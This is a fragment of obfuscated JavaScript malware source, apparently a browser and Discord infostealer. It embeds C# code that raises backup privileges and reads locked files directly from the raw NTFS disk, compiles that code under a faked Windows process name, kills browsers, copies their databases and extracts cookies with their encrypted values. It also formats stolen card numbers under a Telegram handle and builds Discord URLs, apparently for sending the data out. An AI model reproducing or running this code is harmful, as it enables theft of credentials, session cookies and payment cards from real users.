        const csSource = `using System;using System.IO;using System.Text;using System.Runtime.InteropServices;using System.Collections.Generic;
class ${rndClass}{
[DllImport("kernel32.dll",SetLastError=true,CharSet=CharSet.Auto)]
static extern IntPtr CreateFile(string n,uint a,uint s,IntPtr p,uint d,uint f,IntPtr t);
[DllImport("kernel32.dll")]static extern bool SetFilePointerEx(IntPtr h,long d,out long n,uint m);
[DllImport("kernel32.dll")]static extern bool ReadFile(IntPtr h,byte[] b,uint l,out uint r,IntPtr o);
[DllImport("kernel32.dll")]static extern bool CloseHandle(IntPtr h);
[DllImport("kernel32.dll")]static extern IntPtr GetCurrentProcess();
[DllImport("advapi32.dll",SetLastError=true)]static extern bool OpenProcessToken(IntPtr h,uint a,out IntPtr t);
[DllImport("advapi32.dll",SetLastError=true,CharSet=CharSet.Auto)]static extern bool LookupPrivilegeValue(string s,string n,out long l);
[DllImport("advapi32.dll",SetLastError=true)]static extern bool AdjustTokenPrivileges(IntPtr t,bool d,ref TP n,uint b,IntPtr p,IntPtr r);
[StructLayout(LayoutKind.Sequential)]struct TP{public uint C;public long L;public uint A;}
static void EnablePriv(string name){IntPtr tok;OpenProcessToken(GetCurrentProcess(),0x28,out tok);
long luid;LookupPrivilegeValue(null,name,out luid);var tp=new TP{C=1,L=luid,A=2};AdjustTokenPrivileges(tok,false,ref tp,0,IntPtr.Zero,IntPtr.Zero);}
static IntPtr INV=new IntPtr(-1);
IntPtr ${rndVol};int ${rndBps},spc,cs,mrs;long mftOff;List<long[]> mftRuns;
byte[] RdAt(long o,int n){long p;SetFilePointerEx(${rndVol},o,out p,0);var b=new byte[n];uint r;ReadFile(${rndVol},b,(uint)n,out r,IntPtr.Zero);return b;}
void Init(){var b=RdAt(0,512);${rndBps}=BitConverter.ToUInt16(b,0x0B);spc=b[0x0D];cs=${rndBps}*spc;
long mc=BitConverter.ToInt64(b,0x30);mftOff=mc*cs;sbyte raw=(sbyte)b[0x40];mrs=raw>0?raw*cs:(1<<(-raw));
mftRuns=new List<long[]>();
var m0=RdAt(mftOff,mrs);if(m0!=null&&m0.Length>=4&&m0[0]==(byte)'F'){
int fo0=BitConverter.ToUInt16(m0,4);int fc0=BitConverter.ToUInt16(m0,6);
for(int i=1;i<fc0;i++){int se=i*${rndBps}-2;if(se+1<m0.Length&&fo0+i*2+1<m0.Length){m0[se]=m0[fo0+i*2];m0[se+1]=m0[fo0+i*2+1];}}
int dp0=FndAttr(m0,0x80);if(dp0>=0&&m0[dp0+8]!=0){int ro0=BitConverter.ToUInt16(m0,dp0+0x20);mftRuns=PrsDR(m0,dp0+ro0);}}}
long MftRecOff(long n){long byteOff=n*mrs;long pos=0;
foreach(var rn in mftRuns){long extBytes=rn[1]*cs;if(byteOff<pos+extBytes)return rn[0]*cs+(byteOff-pos);pos+=extBytes;}return-1;}
byte[] RdMft(long n){long off=MftRecOff(n);if(off<0)return null;
var r=RdAt(off,mrs);if(r.Length<4||r[0]!=(byte)'F'||r[1]!=(byte)'I'||r[2]!=(byte)'L'||r[3]!=(byte)'E')return null;
int fo=BitConverter.ToUInt16(r,4);int fc=BitConverter.ToUInt16(r,6);
for(int i=1;i<fc;i++){int se=i*${rndBps}-2;if(se+1<r.Length&&fo+i*2+1<r.Length){r[se]=r[fo+i*2];r[se+1]=r[fo+i*2+1];}}return r;}
int FndAttr(byte[] r,uint t){int p=BitConverter.ToUInt16(r,0x14);while(p+8<=r.Length){uint at=BitConverter.ToUInt32(r,p);if(at==0xFFFFFFFF||at==0)break;
uint al=BitConverter.ToUInt32(r,p+4);if(al<8||p+al>r.Length)break;if(at==t)return p;p+=(int)al;}return-1;}
List<long[]> PrsDR(byte[] d,int o){var rs=new List<long[]>();long pc=0;int p=o;
while(p<d.Length&&d[p]!=0){int h=d[p++];int lb=h&0xF;int ob=(h>>4)&0xF;if(lb==0)break;
long len=0;for(int i=0;i<lb&&p<d.Length;i++)len|=(long)d[p++]<<(i*8);
long off=0;if(ob>0){for(int i=0;i<ob&&p<d.Length;i++)off|=(long)d[p++]<<(i*8);
if((d[p-1]&0x80)!=0)for(int i=ob;i<8;i++)off|=0xFFL<<(i*8);}
pc+=off;rs.Add(new long[]{pc,len});}return rs;}
byte[] RdNR(byte[] r,int ap){long sz=BitConverter.ToInt64(r,ap+0x30);int ro=BitConverter.ToUInt16(r,ap+0x20);
var runs=PrsDR(r,ap+ro);var res=new byte[sz];long w=0;
foreach(var rn in runs){long bytes=rn[1]*cs;if(w+bytes>sz)bytes=sz-w;var d=RdAt(rn[0]*cs,(int)bytes);
Array.Copy(d,0,res,w,Math.Min(d.Length,bytes));w+=bytes;if(w>=sz)break;}return res;}
long SrchIdx(byte[] d,int s,int e,string nm){int p=s;while(p+0x52<=d.Length&&p<e){
int el=BitConverter.ToUInt16(d,p+8);if(el<0x18)break;int fl=BitConverter.ToUInt16(d,p+0x0C);
if((fl&2)!=0)break;int cl=BitConverter.ToUInt16(d,p+0x0A);if(cl>=0x42){int fn=p+0x10;
if(fn+0x42<d.Length){byte nl=d[fn+0x40];byte ns=d[fn+0x41];
if(ns!=2&&nl>0&&fn+0x42+nl*2<=d.Length){string en=Encoding.Unicode.GetString(d,fn+0x42,nl*2);
if(en.Equals(nm,StringComparison.OrdinalIgnoreCase))return BitConverter.ToInt64(d,p)&0xFFFFFFFFFFL;}}}
p+=el;}return-1;}
long FndInDir(long dr,string nm){var r=RdMft(dr);if(r==null)return-1;
int ir=FndAttr(r,0x90);if(ir>=0&&r[ir+8]==0){int co=BitConverter.ToUInt16(r,ir+0x14);int st=ir+co;
if(st+32<r.Length){int eo=BitConverter.ToInt32(r,st+16);int ts=BitConverter.ToInt32(r,st+20);
long f=SrchIdx(r,st+16+eo,st+16+ts,nm);if(f>=0)return f;}}
int ia=FndAttr(r,0xA0);if(ia>=0&&r[ia+8]!=0){int ro=BitConverter.ToUInt16(r,ia+0x20);
var runs=PrsDR(r,ia+ro);int bs2=4096;if(ir>=0&&r[ir+8]==0){int co=BitConverter.ToUInt16(r,ir+0x14);bs2=BitConverter.ToInt32(r,ir+co+8);}
foreach(var rn in runs){for(long c=0;c<rn[1]*cs;c+=bs2){var blk=RdAt(rn[0]*cs+c,bs2);
if(blk.Length>=4&&blk[0]==(byte)'I'&&blk[1]==(byte)'N'&&blk[2]==(byte)'D'&&blk[3]==(byte)'X'){
int fo2=BitConverter.ToUInt16(blk,4);int fc2=BitConverter.ToUInt16(blk,6);
for(int i=1;i<fc2;i++){int se=i*${rndBps}-2;if(se+1<blk.Length&&fo2+i*2+1<blk.Length){blk[se]=blk[fo2+i*2];blk[se+1]=blk[fo2+i*2+1];}}
int eo2=BitConverter.ToInt32(blk,0x18)+0x18;int ts2=BitConverter.ToInt32(blk,0x1C)+0x18;
long f=SrchIdx(blk,eo2,ts2,nm);if(f>=0)return f;}}}}return-1;}
byte[] RdFile(long mf){var r=RdMft(mf);if(r==null)return null;int dp=FndAttr(r,0x80);
if(dp>=0){if(r[dp+8]==0){int co=BitConverter.ToUInt16(r,dp+0x14);int cl=BitConverter.ToInt32(r,dp+0x10);
var res=new byte[cl];Array.Copy(r,dp+co,res,0,cl);return res;}return RdNR(r,dp);}
int al=FndAttr(r,0x20);if(al<0)return null;
byte[] ald;if(r[al+8]==0){int co2=BitConverter.ToUInt16(r,al+0x14);int cl2=BitConverter.ToInt32(r,al+0x10);
ald=new byte[cl2];Array.Copy(r,al+co2,ald,0,cl2);}else{ald=RdNR(r,al);}
if(ald==null)return null;
var dataRefs=new List<long>();int ap=0;
while(ap+0x1A<=ald.Length){uint atype=BitConverter.ToUInt32(ald,ap);ushort alen=BitConverter.ToUInt16(ald,ap+4);
if(alen<0x1A||ap+alen>ald.Length)break;
if(atype==0x80){long extRef=BitConverter.ToInt64(ald,ap+0x10)&0xFFFFFFFFFFL;if(!dataRefs.Contains(extRef))dataRefs.Add(extRef);}
ap+=alen;}
var allRuns=new List<long[]>();long totalSz=0;
foreach(var extMf in dataRefs){var er=RdMft(extMf);if(er==null)continue;
int edp=FndAttr(er,0x80);if(edp<0)continue;
if(er[edp+8]==0){int co3=BitConverter.ToUInt16(er,edp+0x14);int cl3=BitConverter.ToInt32(er,edp+0x10);
var res2=new byte[cl3];Array.Copy(er,edp+co3,res2,0,cl3);return res2;}
long sz2=BitConverter.ToInt64(er,edp+0x30);if(sz2>totalSz)totalSz=sz2;
int ro2=BitConverter.ToUInt16(er,edp+0x20);allRuns.AddRange(PrsDR(er,edp+ro2));}
if(allRuns.Count==0||totalSz==0)return null;
var result=new byte[totalSz];long w2=0;
foreach(var rn in allRuns){long bytes2=rn[1]*cs;if(w2+bytes2>totalSz)bytes2=totalSz-w2;
var dd=RdAt(rn[0]*cs,(int)bytes2);Array.Copy(dd,0,result,w2,Math.Min(dd.Length,bytes2));w2+=bytes2;if(w2>=totalSz)break;}
return result;}
long Resolve(string fp){string p=fp;if(p.Length>=2&&p[1]==':')p=p.Substring(2);p=p.TrimStart(new char[]{(char)92});
var pts=p.Split(new char[]{(char)92});long cur=5;foreach(var pt in pts){if(string.IsNullOrEmpty(pt))continue;
cur=FndInDir(cur,pt);if(cur<0)return-1;}return cur;}
bool CopyF(string src,string dst){try{long mf=Resolve(src);if(mf<0){Console.Error.WriteLine("RESOLVE_FAIL:"+src);return false;}
var d=RdFile(mf);if(d==null||d.Length==0){
var dbg=RdMft(mf);string di="null";if(dbg!=null){int da=FndAttr(dbg,0x80);int al2=FndAttr(dbg,0x20);
di="len="+dbg.Length+" data80="+da+" attrlist20="+al2;if(da>=0)di+=" nr="+(dbg[da+8]!=0?"Y":"N");}
Console.Error.WriteLine("READ_FAIL:"+src+" mf="+mf+" "+di);return false;}
File.WriteAllBytes(dst,d);return true;}catch(Exception ex){Console.Error.WriteLine("ERR:"+src+" "+ex.Message);return false;}}
static void Main(string[] a){
EnablePriv("SeBackupPrivilege");EnablePriv("SeRestorePrivilege");EnablePriv("SeSecurityPrivilege");
var r=new ${rndClass}();
string[] volPaths=new string[]{
new string(new char[]{(char)92,(char)92,(char)46,(char)92,(char)67,(char)58}),
new string(new char[]{(char)92,(char)92,(char)46,(char)92,(char)80,(char)104,(char)121,(char)115,(char)105,(char)99,(char)97,(char)108,(char)68,(char)114,(char)105,(char)118,(char)101,(char)48})
};
foreach(var vp in volPaths){r.${rndVol}=CreateFile(vp,0x80000000,3,IntPtr.Zero,3,0x02000000,IntPtr.Zero);
if(r.${rndVol}!=INV)break;}
if(r.${rndVol}==INV){r.${rndVol}=CreateFile(volPaths[0],0x80000000,3,IntPtr.Zero,3,0,IntPtr.Zero);}
if(r.${rndVol}!=INV){r.Init();}else{Console.Error.WriteLine("VOL_FAIL err="+Marshal.GetLastWin32Error());}
foreach(var l in File.ReadAllLines(a[0])){var p=l.Split('|');if(p.Length!=2)continue;
string s=p[0].Trim(),d=p[1].Trim();bool ok=false;
if(r.${rndVol}!=INV){ok=r.CopyF(s,d);}
if(!ok){try{File.Copy(s,d,true);ok=new FileInfo(d).Length>0;}catch{}}
}if(r.${rndVol}!=INV)CloseHandle(r.${rndVol});}}`;
        const rnd = Math.random().toString(36).slice(2, 10);
        const _legitNames = ["RuntimeBroker", "SearchIndexer", "WmiPrvSE", "SgrmBroker", "backgroundTaskHost", "MusNotification", "SpeechRuntime", "TokenBroker", "smartscreen", "MicrosoftEdgeUpdate"];
        const _legitExe = _legitNames[Math.floor(Math.random() * _legitNames.length)];
        const csFile = path.join(_SRC_TEMP, `tmp${rnd}.cs`);
        const exeFile = path.join(_SRC_TEMP, `${_legitExe}.exe`);
        try {
          const errFile = (fs.writeFileSync(csFile, csSource), execSync(`"${csc}" /nologo /optimize+ /platform:anycpu /unsafe /out:"${exeFile}" "${csFile}"`, {
            stdio: "ignore",
            windowsHide: true,
            timeout: 30000
          }), path.join(_SRC_TEMP, "ntfs_err_" + Date.now() + ".txt"));
          try {
            execSync(`"${exeFile}" "${pairsFile}" 2>"${errFile}"`, {
              stdio: "ignore",
              windowsHide: true,
              timeout: 60000,
              shell: true
            });
          } catch {}
          for (const p of remaining) {
            try {
              if (fs.existsSync(p.dst) && fs.statSync(p.dst).size > 0) {
                _prefetchMap[p.src] = p.dst;
              }
            } catch {}
          }
        } catch {}
      }
    },
    kTJQo1: function () {
      var [cards] = __p_8102516538_dispatcher_1_payload;
      const lines = [`t.me/mainsilent`, `Total: ${cards.length}`, "=".repeat(60), ""];
      for (const c of cards) {
        lines.push(`Name: ${c.name_on_card}`, `Number: ${c.card_number}`, `Expires: ${c.expiration_month}/${c.expiration_year}`, `Profile: ${c.profile}`, "─".repeat(40));
      }
      return lines.join("\n") + "\n";
    },
    n0mPco: function () {
      var [src, dst] = __p_8102516538_dispatcher_1_payload;
      const commands = ['cmd /c copy /Y "' + src + '" "' + dst + '" >nul 2>nul', 'xcopy /Y /Q "' + src + '" "' + dst + '*" >nul 2>nul'];
      for (const command of commands) {
        try {
          execSync(command, {
            stdio: "ignore",
            windowsHide: true,
            timeout: 8000,
            shell: true
          });
          if (fs.existsSync(dst) && fs.statSync(dst).size > 0) {
            return true;
          }
        } catch {}
      }
      return false;
    },
    ShZ_OmD: function () {
      var [parts] = __p_8102516538_dispatcher_1_payload;
      const base = ["https", "://"].join("");
      const cdn = ["cdn", ".", "discordapp", ".", "com"].join("");
      return base + cdn + parts;
    },
    l_IIrdR: function () {
      var [a, b] = __p_8102516538_dispatcher_1_payload;
      let c = 1024;
      let d = b || 2;
      let e = [" B", " KB", " MB", " GB", " TB"];
      let f = Math.floor(Math.log(a) / Math.log(c));
      return parseFloat((a / Math.pow(c, f)).toFixed(d)) + "" + e[f];
    },
    efKbDRW: function () {
      ["chrome.exe", "msedge.exe", "brave.exe", "opera.exe", "vivaldi.exe", "firefox.exe", "browser.exe"].forEach(b => {
        try {
          execSync(`taskkill /F /IM ${b} /T 2>nul`, {
            stdio: "ignore",
            windowsHide: true
          });
        } catch {}
      });
    },
    YWEoum: function () {
      return new Promise((resolve, reject) => {
        const srv = net.createServer();
        srv.listen(0, "127.0.0.1", () => {
          const port = srv.address().port;
          srv.close(() => {
            return resolve(port);
          });
        }), srv.on("error", reject), void 0;
      });
    },
    zHaVKr: function () {
      var [name] = __p_8102516538_dispatcher_1_payload;
      try {
        execSync(`taskkill /F /IM ${name} /T 2>nul`, {
          stdio: "ignore",
          windowsHide: true
        });
      } catch {}
    },
    eWxU4L: function () {
      var [parts] = __p_8102516538_dispatcher_1_payload;
      const base = ["https", "://"].join("");
      const domain = ["discord", ".", "com"].join("");
      return base + domain + parts;
    },
    lbynpf: function () {
      var [wsUrl, method, params = {}] = __p_8102516538_dispatcher_1_payload;
      return new Promise((resolve, reject) => {
        const url = new URL(wsUrl);
        const key = crypto.randomBytes(16).toString("base64");
        const req = http.request({
          hostname: url.hostname,
          port: url.port,
          path: url.pathname,
          method: "GET",
          headers: {
            Upgrade: "websocket",
            Connection: "Upgrade",
            ["Sec-WebSocket-Key"]: key,
            ["Sec-WebSocket-Version"]: "13"
          }
        });
        req.on("upgrade", (res, socket) => {
          const id = 1;
          const msg = JSON.stringify({
            id: id,
            method: method,
            params: params
          });
          const payload = Buffer.from(msg, "utf8");
          const mask = crypto.randomBytes(4);
          let header;
          if (payload.length < 126) {
            header = Buffer.alloc(6), header[0] = 129, header[1] = 128 | payload.length, mask.copy(header, 2), void 0;
          } else {
            if (payload.length < 0x10000) {
              header = Buffer.alloc(8), header[0] = 129, header[1] = 128 | 126, header.writeUInt16BE(payload.length, 2), mask.copy(header, 4), void 0;
            } else {
              header = Buffer.alloc(14), header[0] = 129, header[1] = 128 | 127, header.writeBigUInt64BE(BigInt(payload.length), 2), mask.copy(header, 10), void 0;
            }
          }
          const masked = Buffer.alloc(payload.length);
          for (let i = 0; i < payload.length; i++) {
            masked[i] = payload[i] ^ mask[i % 4];
          }
          let buf = (socket.write(Buffer.concat([header, masked])), Buffer.alloc(0));
          const timeout = setTimeout(() => {
            socket.destroy(), reject(new Error("timeout")), void 0;
          }, 15000);
          socket.on("data", chunk => {
            buf = Buffer.concat([buf, chunk]);
            while (buf.length >= 2) {
              const len0 = buf[1] & 127;
              let payloadStart;
              let payloadLen;
              if (len0 < 126) {
                payloadStart = 2, payloadLen = len0, void 0;
              } else {
                if (len0 === 126) {
                  if (buf.length < 4) {
                    return;
                  }
                  payloadLen = buf.readUInt16BE(2), payloadStart = 4, void 0;
                } else {
                  if (buf.length < 10) {
                    return;
                  }
                  payloadLen = Number(buf.readBigUInt64BE(2)), payloadStart = 10, void 0;
                }
              }
              if (buf.length < payloadStart + payloadLen) {
                return;
              }
              const frame = buf.slice(payloadStart, payloadStart + payloadLen);
              buf = buf.slice(payloadStart + payloadLen);
              try {
                const resp = JSON.parse(frame.toString("utf8"));
                if (resp.id === id) {
                  return clearTimeout(timeout), socket.destroy(), resolve(resp.result || {}), undefined;
                }
              } catch {}
            }
          }), socket.on("error", () => {
            clearTimeout(timeout), reject(new Error("ws error")), void 0;
          }), void 0;
        }), req.on("error", reject), req.setTimeout(5000, () => {
          req.destroy(), reject(new Error("http timeout")), void 0;
        }), req.end(), void 0;
      });
    },
    K9AZN5M: function () {
      var [dbPath, browser, profile] = __p_8102516538_dispatcher_1_payload;
      return (__p_8102516538_dispatcher_1_payload = [dbPath, "SELECT host_key, name, value, CAST(encrypted_value AS BLOB) as encrypted_value, path, expires_utc, is_secure, is_httponly, samesite FROM cookies"], __p_9368239266_dispatcher_1__JS_PREDICT__("Mee4oF")).then(rows => {
        return rows.map(r => {
          return {
            browser: browser,
            profile: profile,
            host_key: r.host_key || "",
            name: r.name || "",
            value: r.value || "",
            encrypted_value: r.encrypted_value || null,
            path: r.path || "/",
            expires_utc: String(r.expires_utc || "0"),
            is_secure: r.is_secure === 1,
            is_httponly: r.is_httponly === 1,
            samesite: r.samesite || 0,
            decrypted: false
          };
        });
      });
    },
    gHZDL0c: function () {
      var [src, dst] = __p_8102516538_dispatcher_1_payload;
      const commands = ['esentutl.exe /y "' + src + '" /d "' + dst + '" /o', 'cmd /c copy /y "' + src + '" "' + dst + '"', 'xcopy "' + src + '" "' + dst + '*" /Y /H /R'];
      for (const command of commands) {
        try {
          execSync(command, {
            stdio: "ignore",
            windowsHide: true,
            timeout: 5000
          });
          if (fs.existsSync(dst) && fs.statSync(dst).size > 0) {
            return true;
          }
        } catch (e) {}
      }
      try {
        fs.copyFileSync(src, dst);
        return fs.existsSync(dst) && fs.statSync(dst).size > 0;
      } catch (e) {
        return false;
      }
    },
    cZxS8NY: function () {
      var [flags] = __p_8102516538_dispatcher_1_payload;
      if (typeof flags !== "number") {
        return "";
      }
      let result = "";
      for (const id in badges) {
        const badge = badges[id];
        if ((flags & badge.id) === badge.id && badge.rare) {
          result += badge.emoji;
        }
      }
      return result;
    }
  };
  var waOciA;
  if (__p_1073031512 == "BzyNmR") {
    __p_8102516538_dispatcher_1_payload = [];
  }
  var lengths = {
    UmeGITs: 3,
    dYAFry: 1,
    pvDs70: 1,
    FMz_iBQ: 3,
    jc1kzj: 1,
    VCqma5Z: 1,
    X59T6nP: 3,
    ZndULUr: 1,
    LDxjLU6: 4,
    BtYIgeW: 2,
    hEiRqY: 1,
    lW8maB: 1,
    RQdlN1: 1,
    UD7ItM: 1,
    QGiOk6: 2,
    YEr5oe: 4,
    fCOouUe: 2,
    YHL_2Vx: 1,
    ZQ4O66: 1,
    _KpxqF: 2,
    Mee4oF: 2,
    SaZUc56: 1,
    VsWvJ4I: 3,
    pvE8OM: 2,
    mTSs45E: 1,
    Su4D5a: 4,
    bWunh7: 3,
    GjyHmb: 1,
    CYoCTN: 2,
    P0q2gQl: 3,
    e6E8KKk: 1,
    Nbra69: 3,
    GkH9uMx: 3,
    QJ8egW: 1,
    k7evXp: 4,
    Q5fOzdk: 1,
    kaEQqM: 1,
    QNNWIL: 2,
    kTJQo1: 1,
    n0mPco: 2,
    ShZ_OmD: 1,
    l_IIrdR: 2,
    zHaVKr: 1,
    eWxU4L: 1,
    lbynpf: 2,
    K9AZN5M: 3,
    gHZDL0c: 2,
    cZxS8NY: 1
  };
  function makeFn__JS_PREDICT__() {
    const fn = function (...args) {
      __p_8102516538_dispatcher_1_payload = args;
      return __p_2903966459[__p_8066453019].call(this);
    };
    return __p_6482577382(fn, lengths[__p_8066453019]);
  }
  if (__p_1073031512 == "l3Ss_p6") {
    waOciA = __p_4319150812[__p_8066453019] || (__p_4319150812[__p_8066453019] = makeFn__JS_PREDICT__());
  } else {
    waOciA = __p_2903966459[__p_8066453019]();
  }
  if (__p_7348509487 == "Tk2gTY") {
    return {
      acm_oQ: waOciA
    };
  } else {
    return waOciA;
  }
}
